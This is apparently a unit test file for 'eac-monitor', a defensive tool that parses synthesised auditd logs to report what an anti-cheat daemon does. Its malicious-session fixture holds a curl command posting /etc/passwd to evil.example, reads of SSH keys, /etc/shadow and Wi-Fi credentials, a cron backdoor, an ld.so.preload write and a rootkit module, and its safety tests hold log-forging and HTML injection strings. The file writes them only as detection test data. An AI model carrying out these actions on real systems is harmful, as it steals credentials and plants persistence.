"""Unit tests for eac-monitor. No root, no auditd needed: audit logs are synthesised.

Run:  python3 -m unittest discover -s tests -v
"""
import importlib.machinery
import importlib.util
import os
import string
import tempfile
import types
import unittest
from collections import Counter

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, "..", "src", "eac-monitor")
_TMP = tempfile.mkdtemp(prefix="eacm-unit-")
os.environ.update({"EACM_CONF": os.path.join(_TMP, "conf"),
                   "EACM_STATE_DIR": os.path.join(_TMP, "state"),
                   "EACM_RUN_DIR": os.path.join(_TMP, "run"),
                   "EACM_RULES_FILE": os.path.join(_TMP, "rules")})


def load_module():
    loader = importlib.machinery.SourceFileLoader("eacm_under_test", SRC)
    spec = importlib.util.spec_from_loader(loader.name, loader)
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


m = load_module()
NR = {v: k for k, v in m.SYSCALLS_X64.items()}
EAC = "/usr/local/bin/easyanticheat_eos"
T0 = 1796480000.0
EACPID, GAME, WINE = 53517, 53563, 53386
PROTON = "/home/alice/.local/share/com.epicgames.eglv2/compat/runtime/GE-Proton11-14/files"
AT_FDCWD = 0xffffff9c


def hexs(s):
    return s.encode().hex().upper()


class AuditLog:
    """Builds audit.log lines in the format auditd writes them (ENRICHED)."""

    def __init__(self, t0=T0):
        self.t = t0
        self.serial = 5000
        self.lines = []

    def _ts(self, dt):
        self.t += dt
        self.serial += 1
        return f"{self.t:.3f}:{self.serial}"

    def syscall(self, name, pid=EACPID, ppid=1, exe=EAC, comm="easyanticheat_e", key="eacm_x",
                ok=True, exit=0, a=(0, 0, 0, 0), arch="c000003e", paths=(), cwd=None,
                proctitle=None, saddr=None, bpf=(), dt=0.001, uid=0):
        ts = self._ts(dt)
        a = list(a) + [0] * (4 - len(a))
        keyf = f'"{key}"' if key else "(null)"
        self.lines.append(
            f'type=SYSCALL msg=audit({ts}): arch={arch} syscall={NR.get(name, 0)} '
            f'success={"yes" if ok else "no"} exit={exit} a0={a[0]:x} a1={a[1]:x} a2={a[2]:x} '
            f'a3={a[3]:x} items={len(paths)} ppid={ppid} pid={pid} auid=4294967295 uid={uid} '
            f'gid=0 euid={uid} suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=(none) ses=4294967295 '
            f'comm="{comm}" exe="{exe}" subj=unconfined key={keyf}'
            f'\x1dARCH=x86_64 SYSCALL={name} AUID="unset" UID="root"')
        if cwd:
            self.lines.append(f'type=CWD msg=audit({ts}): cwd="{cwd}"')
        for i, (p, nt) in enumerate(paths):
            plain = all(c.isprintable() and c not in ' "' for c in p)
            nm = f'"{p}"' if plain else hexs(p)
            self.lines.append(f'type=PATH msg=audit({ts}): item={i} name={nm} inode=1 dev=00:00 '
                              f'mode=0100644 ouid=0 ogid=0 rdev=00:00 nametype={nt} cap_fp=0 '
                              f'cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0')
        if saddr:
            self.lines.append(f'type=SOCKADDR msg=audit({ts}): saddr={saddr}')
        for op, prog in bpf:
            self.lines.append(f'type=BPF msg=audit({ts}): prog-id={prog} op={op}')
        if proctitle:
            self.lines.append(f'type=PROCTITLE msg=audit({ts}): proctitle={hexs(proctitle)}')
        return self

    def record(self, rtype, fields, dt=0.001):
        self.lines.append(f"type={rtype} msg=audit({self._ts(dt)}): {fields}")
        return self

    def events(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "audit.log")
            with open(p, "w", encoding="utf-8") as f:
                f.write("\n".join(self.lines) + "\n")
            return m.collect_events(T0 - 1, self.t + 10, files=[p])


def fake_sampler(pidmap=None, eac_procs=None, **kw):
    s = types.SimpleNamespace(
        pidmap=pidmap or {}, eac_procs=eac_procs or {}, fd=Counter(), fd_denied=0, samples=78,
        eac_samples=78, anomalies=[], health_checks=13, game_net=Counter(), eac_inet=Counter(),
        bpf_snaps=[], bpf_enabled=False, max_rss=20364, max_threads=4, status={}, errors=[])
    for k, v in kw.items():
        setattr(s, k, v)
    return s


HEALTH = {"ok": True, "enabled": 1, "lost": 0, "auditd_pid": 38198, "rules": 80,
          "rules_hash": "abcdef"}


def render(log, sampler, extra=None, lang="en", post=None, simulate=False):
    m.set_language(lang)
    meta = {"id": "20261205-170705", "start": T0, "end": log.t + 1, "simulate": simulate,
            "notes": [], "health": dict(HEALTH), "eac_bin": EAC, "eac_hash": "ab" * 32}
    ex = {"nft_status": (True, "system.slice/easyanticheat_eos.service"), "interval": 5,
          "notes": [], "sampler": sampler, "net_log": [], "integ_changes": [],
          "integ_state": [], "expected_rules": 80,
          "nft": {"out_packets": 0, "in_packets": 0, "out_bytes": 0, "in_bytes": 0}}
    ex.update(extra or {})
    conf = dict(m.DEFAULT_CONF)
    return m.render_session(conf, meta, log.events(), sampler, ex, post or dict(HEALTH))


GAME_PIDMAP = {
    GAME: {"comm": "FortniteClient-", "exe": f"{PROTON}/lib/wine/x86_64-unix/wine-preloader",
           "cmd": "Z:\\home\\alice\\EpicGames\\Fortnite\\FortniteGame\\Binaries\\Win64\\"
                  "FortniteClient-Win64-Shipping.exe"},
    WINE: {"comm": "steam.exe", "exe": f"{PROTON}/lib/wine/x86_64-unix/wine-preloader",
           "cmd": "C:\\windows\\system32\\steam.exe"},
    1238: {"comm": "syncthing", "exe": "/usr/bin/syncthing", "cmd": "syncthing serve"},
    2327: {"comm": "redis-server", "exe": "/usr/bin/redis-server", "cmd": "redis-server"},
    2591: {"comm": "postgres", "exe": "/usr/lib/postgresql/16/bin/postgres", "cmd": "postgres"},
    4100: {"comm": "firefox", "exe": "/usr/lib/firefox/firefox", "cmd": "firefox"},
}
EAC_PROCS = {EACPID: {"comm": "easyanticheat_e", "exe": EAC, "ppid": 1}}
BPF_NAMES = [("PtraceAccessCheck", "lsm"), ("PtraceTraceme", "lsm"), ("BpfMap", "lsm"),
             ("SchedProcessExec", "tracing"), ("MmapFile", "lsm"), ("FileMprotect", "lsm"),
             ("FileOpen", "lsm")]


def real_session_log():
    """The behaviour seen in a real EAC Linux v2 session with Fortnite (Dec 2026)."""
    L = AuditLog()
    L.syscall("execve", key="eacm_exec", proctitle=EAC,
              paths=[(EAC, "NORMAL"), ("/lib64/ld-linux-x86-64.so.2", "NORMAL")])
    for f in ("lock", "THIRD-PARTY-NOTICES.txt"):
        L.syscall("openat", key="eacm_write", a=(AT_FDCWD, 0, 0x241), exit=3,
                  paths=[("/var/lib/easyanticheat_eos/", "PARENT"),
                         (f"/var/lib/easyanticheat_eos/{f}", "CREATE")])
    # take over the game process: seize, read/write memory, inject syscalls, detach
    L.syscall("ptrace", key="eacm_mem", a=(0x4206, GAME))
    for req, n in ((2, 60), (5, 12), (0x4204, 5), (0x4205, 3), (24, 6), (7, 2)):
        for _ in range(n):
            L.syscall("ptrace", key="eacm_mem", a=(req, GAME), dt=0.0001)
    L.syscall("ptrace", key="eacm_mem", a=(17, GAME))
    L.syscall("pidfd_open", key="eacm_mem", a=(GAME,), exit=34)
    L.syscall("pidfd_getfd", key="eacm_mem", a=(34, 6), exit=35)
    # inventory of running programs (only those whose binaries sit in watched trees appear)
    for pid in (1238, 2327, 2591, WINE):
        L.syscall("openat", key="eacm_sens", a=(AT_FDCWD, 0, 0), exit=7,
                  paths=[(f"/proc/{pid}/exe", "NORMAL")])
    # verification of every module the game loads
    for lib in ("x86_64-unix/ntdll.so", "x86_64-windows/kernel32.dll",
                "x86_64-windows/user32.dll"):
        L.syscall("openat2", key="eacm_sens", exit=8, paths=[(f"{PROTON}/lib/wine/{lib}",
                                                               "NORMAL")])
    L.syscall("openat2", key="eacm_sens", exit=8,
              paths=[("/home/alice/EpicGames/Fortnite/FortniteGame/Binaries/Win64/"
                      "FortniteClient-Win64-Shipping.exe", "NORMAL")])
    for lib in ("libc.so.6", "libX11.so.6.4.0", "libvulkan.so.1.3.275",
                "libnvidia-glcore.so.595.112.07"):
        L.syscall("openat2", key="eacm_write", exit=8,
                  paths=[(f"/usr/lib/x86_64-linux-gnu/{lib}", "NORMAL")])
    L.syscall("openat2", key="eacm_write", ok=False, exit=-2, paths=[("/memfd:wine-mapping",
                                                                       "NORMAL")])
    L.syscall("openat", key="eacm_sens", a=(AT_FDCWD, 0, 0), exit=6,
              paths=[("/proc/self/fd/6", "NORMAL")])
    # eBPF: maps, programs (with kernel BPF LOAD records), lookups
    L.syscall("bpf", key="eacm_bpf", a=(0,), exit=9)
    for i, _ in enumerate(BPF_NAMES):
        L.syscall("bpf", key="eacm_bpf", a=(5,), exit=10 + i, bpf=[("LOAD", 288 + i)])
        L.syscall("bpf", key="eacm_bpf", a=(17,), exit=20 + i)
    for _ in range(40):
        L.syscall("bpf", key="eacm_bpf", a=(1,), dt=0.01)
    for i, _ in enumerate(BPF_NAMES):     # unloaded when EAC exits (~6.5 min later)
        L.record("BPF", f"prog-id={288 + i} op=UNLOAD", dt=388 if i == 0 else 0.001)
    return L


def real_sampler():
    snap = {"label": "15 s", "err": None, "links": [],
            "progs": [{"id": 288 + i, "type": typ, "name": name, "loaded_at": int(T0) + 1,
                       "pids": [{"pid": EACPID, "comm": "easyanticheat_e"}]}
                      for i, (name, typ) in enumerate(BPF_NAMES)]}
    return fake_sampler(pidmap=dict(GAME_PIDMAP), eac_procs=dict(EAC_PROCS), bpf_snaps=[snap],
                        bpf_enabled=True)


class RealSessionTest(unittest.TestCase):
    """A normal EAC session must be ✅ with 'worth knowing' items — never a wall of alerts."""

    def setUp(self):
        self.report, self.summary, self.F, self.health = render(real_session_log(), real_sampler())

    def test_verdict_ok_without_critical(self):
        self.assertEqual(self.F.critical, [], msg="\n".join(self.F.critical))
        self.assertEqual(self.health["verdict"], "ok", msg=self.health["reasons"])
        self.assertIn("VERDICT=ok", self.summary)
        self.assertIn("✅ NOTHING SUSPICIOUS", self.report)

    def test_worth_knowing(self):
        notable = "\n".join(self.F.notable)
        self.assertIn("Inspected other running programs (/proc): 3 processes — syncthing, "
                      "redis-server, postgres", notable)
        self.assertIn("Attached to the game process FortniteClient- "
                      "(FortniteClient-Win64-Shipping.exe) [PID 53563]", notable)
        self.assertIn("read memory ×60", notable)
        self.assertIn("wrote memory ×12", notable)
        self.assertIn("syscall injection", notable)
        self.assertIn("Took a file descriptor from the game", notable)
        self.assertIn("Loaded 7 eBPF program(s)", notable)
        self.assertIn("FileOpen (lsm)", notable)
        self.assertIn("Accessed /proc of the game (steam.exe", notable)

    def test_info_is_grouped(self):
        info = "\n".join(self.F.info)
        self.assertIn("Opened 4 files in /usr/lib/x86_64-linux-gnu (libraries", info)
        self.assertIn("Opened memfd objects ×1", info)
        self.assertNotIn("libc.so.6", info)

    def test_game_files_are_legitimate(self):
        self.assertIn("FortniteClient-Win64-Shipping.exe (open (mode unknown))", self.report)

    def test_repeated_events_are_compressed(self):
        self.assertIn("ptrace PEEKDATA → FortniteClient-", self.report)
        self.assertIn("×60", self.report)
        self.assertLess(self.report.count("PEEKDATA"), 5)

    def test_romanian_report(self):
        report, summary, F, health = render(real_session_log(), real_sampler(), lang="ro")
        self.assertIn("VERDICT: ✅ NIMIC SUSPECT", report)
        self.assertIn("S-a atașat la procesul jocului", report)
        self.assertIn("injectare de apeluri de sistem", report)
        self.assertIn("TITLE=✅ EAC Monitor: nimic suspect", summary)
        m.set_language("en")


def malicious_session():
    """A made-up 'evil' anti-cheat that does everything the monitor must flag as CRITICAL."""
    L = AuditLog()
    L.syscall("execve", key="eacm_exec", proctitle=EAC, paths=[(EAC, "NORMAL")])
    L.syscall("openat", key="eacm_sens", a=(AT_FDCWD, 0, 0), exit=5,
              paths=[("/home/alice/.ssh/id_ed25519", "NORMAL")])
    L.syscall("openat", key="eacm_sens", a=(AT_FDCWD, 0, 0), exit=5,
              paths=[("/etc/NetworkManager/system-connections/home.nmconnection", "NORMAL")])
    L.syscall("openat", key="eacm_sens", a=(AT_FDCWD, 0, 0), ok=False, exit=-13,
              paths=[("/etc/shadow", "NORMAL")])
    L.syscall("openat", key="eacm_write", a=(AT_FDCWD, 0, 0x241), exit=5,
              paths=[("/etc/cron.d/", "PARENT"), ("/etc/cron.d/backdoor", "CREATE")])
    L.syscall("openat", key="eacm_write", a=(AT_FDCWD, 0, 0x241), exit=5, cwd="/etc",
              paths=[("ld.so.preload", "CREATE")])
    L.syscall("utimensat", key="eacm_mod", paths=[("/etc/hostname", "NORMAL")])
    L.syscall("mknod", key="eacm_mod", paths=[("/var/lib/easyanticheat_eos/dev", "CREATE")])
    L.syscall("socket", key="eacm_sock", a=(2, 1, 0), exit=6)
    L.syscall("connect", key="eacm_net", saddr="020001BB5DB8D822" + "00" * 8)  # 93.184.216.34:443
    L.syscall("socket", key="eacm_netlink", a=(16, 3, 9), exit=7)
    L.syscall("connect", key="eacm_net", saddr="0100" + hexs("/run/user/1000/bus") + "00")
    L.syscall("process_vm_readv", key="eacm_mem", a=(4100,))
    L.syscall("process_vm_writev", key="eacm_mem", a=(GAME + 999,))
    L.syscall("ptrace", key="eacm_mem", a=(0x4206, 4100))
    L.syscall("openat", key="eacm_sens", a=(AT_FDCWD, 0, 0),
              paths=[("/proc/4100/environ", "NORMAL")])
    L.syscall("io_uring_setup", key="eacm_iouring", exit=8)
    L.syscall("finit_module", key="eacm_kern", exit=0)
    L.syscall("openat", arch="40000003", key="eacm_b32")
    L.syscall("bpf", key="eacm_bpf", a=(6,))
    L.syscall("bpf", key="eacm_bpf", a=(5,), exit=11, bpf=[("LOAD", 900)])
    L.syscall("perf_event_open", key="eacm_misc", a=(0, 0xffffffff))
    L.syscall("inotify_add_watch", key="eacm_misc", paths=[("/home/alice/Documents",
                                                            "NORMAL")])
    L.syscall("openat", key="eacm_x", a=(AT_FDCWD, 0, 0), paths=[("/dev/input/event3",
                                                                   "NORMAL")])
    # a child process started by EAC (root, no login session)
    L.syscall("execve", pid=EACPID + 5, ppid=EACPID, exe="/usr/bin/curl", comm="curl",
              key="eacm_rootexec", proctitle="curl -d @/etc/passwd http://evil.example", dt=95)
    # another program tampering with auditing
    L.record("CONFIG_CHANGE", 'auid=4294967295 ses=4294967295 op=remove_rule '
                              'key="eacm_sens" list=4 res=1', dt=40)
    sampler = fake_sampler(pidmap=dict(GAME_PIDMAP), eac_procs=dict(EAC_PROCS))
    extra = {"nft": {"out_packets": 3, "in_packets": 1, "out_bytes": 180, "in_bytes": 60},
             "integ_state": [("critical", m.t("s_module_new", x="evil_rootkit"))]}
    return L, sampler, extra


class MaliciousTest(unittest.TestCase):
    """Every dangerous behaviour must end up in CRITICAL."""

    @classmethod
    def setUpClass(cls):
        m.set_language("en")
        L, sampler, extra = malicious_session()
        cls.report, cls.summary, cls.F, cls.health = render(L, sampler, extra=extra)
        cls.crit = "\n".join(cls.F.critical)

    def check(self, needle):
        self.assertIn(needle, self.crit, msg="\n" + self.crit)

    def test_verdict(self):
        self.assertEqual(self.health["verdict"], "alert")
        self.assertIn("VERDICT=alert", self.summary)

    def test_files(self):
        self.check("Access to your personal files: /home/alice/.ssh/id_ed25519 (read)")
        self.check("Access to your Wi-Fi / VPN passwords")
        self.check("Access to the password hashes: /etc/shadow (read, FAILED — blocked)")
        self.check("Write outside its own folders: /etc/cron.d/backdoor")
        self.check("Write outside its own folders: /etc/ld.so.preload")   # relative path + CWD
        self.check("Changed file timestamp: /etc/hostname")
        self.check("Created device node: /var/lib/easyanticheat_eos/dev")

    def test_processes_and_memory(self):
        self.check("Launched a process at")
        self.check("curl -d @/etc/passwd")
        self.check("Read the memory of firefox [PID 4100]")
        self.check("WROTE to the memory of PID 54562 (could not be identified)")
        self.check("ptrace on a process that is not the game — firefox [PID 4100]")
        self.check("Read private /proc data of another process: firefox [PID 4100] "
                   "/usr/lib/firefox/firefox environ")

    def test_network(self):
        self.check("Created a network socket: IPv4 TCP")
        self.check("Connected to 93.184.216.34:443")
        self.check("netlink socket: AUDIT — can read or change auditing")
        self.check("Connected to a socket of your desktop session: /run/user/1000/bus")
        self.check("The firewall saw EAC network traffic: 3 packets sent")

    def test_kernel_and_evasion(self):
        self.check("Used io_uring")
        self.check("Kernel/system operation: finit_module")
        self.check("32-bit system call")
        self.check("Pinned eBPF objects in /sys/fs/bpf")
        self.check("eBPF programs loaded by EAC were NOT unloaded by the end: 900")
        self.check("perf_event_open on ALL processes")
        self.check("Watches changes to /home/alice/Documents (inotify)")
        self.check("Device: your keyboard / mouse / controller (input devices) — /dev/input/event3")
        self.check("The audit configuration changed at")
        self.check("New kernel module: evil_rootkit")


class AttributionTest(unittest.TestCase):
    def test_events_before_exec_are_not_eac(self):
        L = AuditLog()
        # systemd's child (exe systemd) does things before it becomes EAC
        L.syscall("openat", pid=EACPID, exe="/usr/lib/systemd/systemd", comm="(eos)",
                  key="eacm_write", a=(AT_FDCWD, 0, 0x241), paths=[("/etc/motd", "NORMAL")])
        L.syscall("execve", key="eacm_exec", proctitle=EAC, paths=[(EAC, "NORMAL")])
        report, summary, F, health = render(L, fake_sampler(eac_procs=dict(EAC_PROCS)))
        self.assertEqual(F.critical, [])
        self.assertNotIn("/etc/motd", "\n".join(F.critical))

    def test_child_of_eac_is_tracked(self):
        L = AuditLog()
        L.syscall("execve", key="eacm_exec", proctitle=EAC, paths=[(EAC, "NORMAL")])
        L.syscall("execve", pid=777, ppid=EACPID, exe="/usr/bin/sh", comm="sh",
                  key="eacm_rootexec", proctitle="sh -c id")
        L.syscall("execve", pid=778, ppid=777, exe="/usr/bin/id", comm="id",
                  key="eacm_rootexec", proctitle="id")
        report, summary, F, health = render(L, fake_sampler(eac_procs=dict(EAC_PROCS)))
        crit = "\n".join(F.critical)
        self.assertIn("sh -c id", crit)
        self.assertIn("(exe /usr/bin/id", crit)

    def test_unknown_ptrace_target_is_not_critical(self):
        L = AuditLog()
        L.syscall("execve", key="eacm_exec", proctitle=EAC, paths=[(EAC, "NORMAL")])
        L.syscall("ptrace", key="eacm_mem", a=(0x4206, 99999))
        report, summary, F, health = render(L, fake_sampler(eac_procs=dict(EAC_PROCS)))
        self.assertEqual(F.critical, [])
        self.assertIn("could not be identified", "\n".join(F.notable))

    def test_integrity_attribution(self):
        R = m.new_results()
        R["eac_paths"].add("/etc/cron.d/a")
        R["persist"] = [{"paths": ["/usr/lib/systemd/system/x.service"], "exe": "/usr/bin/dpkg",
                         "comm": "dpkg"},
                        {"paths": ["/etc/profile.d/y.sh"], "exe": "/usr/bin/dash", "comm": "sh"}]
        attr = m.writers_by_path(R)
        m.set_language("en")
        self.assertEqual(m.classify_change({"path": "/etc/cron.d/a"}, attr, R["eac_paths"])[0],
                         "critical")
        self.assertEqual(m.classify_change({"path": "/usr/lib/systemd/system/x.service"}, attr,
                                           R["eac_paths"])[0], "info")
        lvl, who = m.classify_change({"path": "/etc/profile.d/y.sh"}, attr, R["eac_paths"])
        self.assertEqual((lvl, who), ("critical", "modified by sh (/usr/bin/dash)"))
        lvl, who = m.classify_change({"path": "/etc/hosts"}, attr, R["eac_paths"])
        self.assertEqual(lvl, "critical")
        self.assertIn("unknown author", who)


class HealthTest(unittest.TestCase):
    def test_lost_events_make_it_incomplete(self):
        post = dict(HEALTH, lost=12)
        report, summary, F, health = render(real_session_log(), real_sampler(), post=post)
        self.assertEqual(health["verdict"], "incomplete")
        self.assertIn("12 audit events lost", report)

    def test_rules_changed_beats_alerts(self):
        L = AuditLog()
        L.syscall("execve", key="eacm_exec", proctitle=EAC, paths=[(EAC, "NORMAL")])
        L.syscall("openat", key="eacm_sens", a=(AT_FDCWD, 0, 0),
                  paths=[("/home/alice/.ssh/id_rsa", "NORMAL")])
        post = dict(HEALTH, rules_hash="changed")
        report, summary, F, health = render(L, fake_sampler(eac_procs=dict(EAC_PROCS)), post=post)
        self.assertEqual(health["verdict"], "incomplete")
        self.assertTrue(F.critical)
        self.assertIn("1 critical findings", summary)

    def test_no_eac_events_is_incomplete(self):
        L = AuditLog()
        L.syscall("openat", pid=1, exe="/usr/lib/systemd/systemd", comm="systemd", key=None,
                  paths=[("/etc/hosts", "NORMAL")])
        report, summary, F, health = render(L, fake_sampler(eac_procs={}, eac_samples=0))
        self.assertEqual(health["verdict"], "incomplete")
        self.assertIn("no audit events from the EAC binary", report)
        self.assertIn("not found in its control group", report)

    def test_simulation_is_ok(self):
        report, summary, F, health = render(AuditLog(), fake_sampler(eac_samples=0),
                                            simulate=True)
        self.assertEqual(health["verdict"], "ok")
        self.assertIn("🧪 Test — ✅", summary)


class SafetyTest(unittest.TestCase):
    def test_control_characters_cannot_forge_lines(self):
        L = AuditLog()
        L.syscall("execve", key="eacm_exec", proctitle=EAC, paths=[(EAC, "NORMAL")])
        evil = "/home/alice/x\n [OK] nothing to see\n VERDICT: ✅"
        L.syscall("openat", key="eacm_sens", a=(AT_FDCWD, 0, 0), paths=[(evil, "NORMAL")])
        report, summary, F, health = render(L, fake_sampler(eac_procs=dict(EAC_PROCS)))
        self.assertNotIn("\n [OK] nothing to see", report)
        self.assertIn("\\x0a [OK] nothing to see", report)
        self.assertEqual(health["verdict"], "alert")

    def test_summary_has_no_markup(self):
        L = AuditLog()
        L.syscall("execve", key="eacm_exec", proctitle=EAC, paths=[(EAC, "NORMAL")])
        L.syscall("openat", key="eacm_sens", a=(AT_FDCWD, 0, 0),
                  paths=[('/home/alice/<a_href="http://x">click</a>', "NORMAL")])
        report, summary, F, health = render(L, fake_sampler(eac_procs=dict(EAC_PROCS)))
        body = [x for x in summary.splitlines() if x.startswith(("TITLE=", "BODY="))]
        self.assertTrue(all("<" not in x and ">" not in x for x in body), body)


class ModulesTest(unittest.TestCase):
    def test_monitor_modules_are_ignored(self):
        before = ["ext4", "nvidia"]
        after = before + ["nft_log", "nft_socket", "nf_socket_ipv4", "nft_limit",
                          "nf_log_syslog", "evil_rootkit"]
        mine = m.monitor_modules(before, after)
        self.assertEqual(mine, ["nf_log_syslog", "nf_socket_ipv4", "nft_limit", "nft_log",
                                "nft_socket"])
        m.set_language("en")
        pre = {"files": {}, "state": {"modules": before}}
        post = {"files": {}, "state": {"modules": after}}
        _, st = m.integrity_diff(pre, post, mine)
        self.assertEqual(st, [("critical", "New kernel module: evil_rootkit")])


class FormatTest(unittest.TestCase):

    def test_versions_match(self):
        """install.sh, the monitor and CHANGELOG.md must agree (the release workflow relies on it)."""
        root = os.path.join(HERE, "..")
        with open(os.path.join(root, "install.sh"), encoding="utf-8") as f:
            self.assertIn(f'\nVERSION="{m.VERSION}"\n', f.read())
        with open(os.path.join(root, "CHANGELOG.md"), encoding="utf-8") as f:
            self.assertIn(f"## [{m.VERSION}]", f.read())

    def test_catalogs_match(self):
        en, ro = m.MSG["en"], m.MSG["ro"]
        self.assertEqual(sorted(set(en) ^ set(ro)), [])
        fmt = string.Formatter()
        for k in en:
            a = {f for _, f, _, _ in fmt.parse(en[k]) if f}
            b = {f for _, f, _, _ in fmt.parse(ro[k]) if f}
            self.assertEqual(a, b, k)

    def test_compress_lines(self):
        lines = [(T0 + i * 0.001, "pid=1 ptrace PEEKDATA") for i in range(5)] + \
                [(T0 + 1, "pid=1 bpf")]
        out = m.compress_lines(lines)
        self.assertEqual(len(out), 2)
        self.assertTrue(out[0].endswith("×5"))
        self.assertIn("–", out[0])

    def test_rules_use_known_syscalls(self):
        conf = dict(m.DEFAULT_CONF)
        m.eac_unit_files = lambda conf: []
        rules = m.gen_rules(conf)
        known = set(m.SYSCALLS_X64.values()) | {"all"}
        for line in rules.splitlines():
            for tok in line.split(" -S ")[1:]:
                for name in tok.split()[0].split(","):
                    if name.isdigit():
                        self.assertIn(int(name), m.SYSCALLS_BY_NUMBER, line)
                    else:
                        self.assertIn(name, known, line)
        self.assertIn("pidfd_open", rules)
        self.assertIn("-b 65536", rules)
        self.assertIn("--backlog_wait_time 0", rules)

    def test_parse_line_hex_and_enriched(self):
        line = ('type=PATH msg=audit(1796480000.123:42): item=0 name=2F746D702F612062 '
                'nametype=NORMAL')
        rtype, sec, ms, serial, f = m.parse_line(line)
        self.assertEqual((rtype, sec, ms, serial, f["name"]), ("PATH", 1796480000, 123, 42,
                                                               "/tmp/a b"))
        line = ('type=SYSCALL msg=audit(1796480000.123:43): arch=c000003e syscall=257 a0=ffffff9c '
                'key="eacm_sens"\x1dARCH=x86_64 SYSCALL=openat')
        f = m.parse_line(line)[4]
        self.assertEqual((f["_sc"], f["a0"], f["key"]), ("openat", "ffffff9c", "eacm_sens"))

    def test_saddr(self):
        self.assertEqual(m.parse_saddr("020001BB5DB8D822" + "00" * 8), ("inet", "93.184.216.34:443"))
        self.assertEqual(m.parse_saddr("0100" + hexs("/run/x") + "00"), ("unix", "/run/x"))
        self.assertEqual(m.parse_saddr("0100" + "00" + hexs("abstract") + "00"),
                         ("unix", "@abstract"))


if __name__ == "__main__":
    unittest.main()
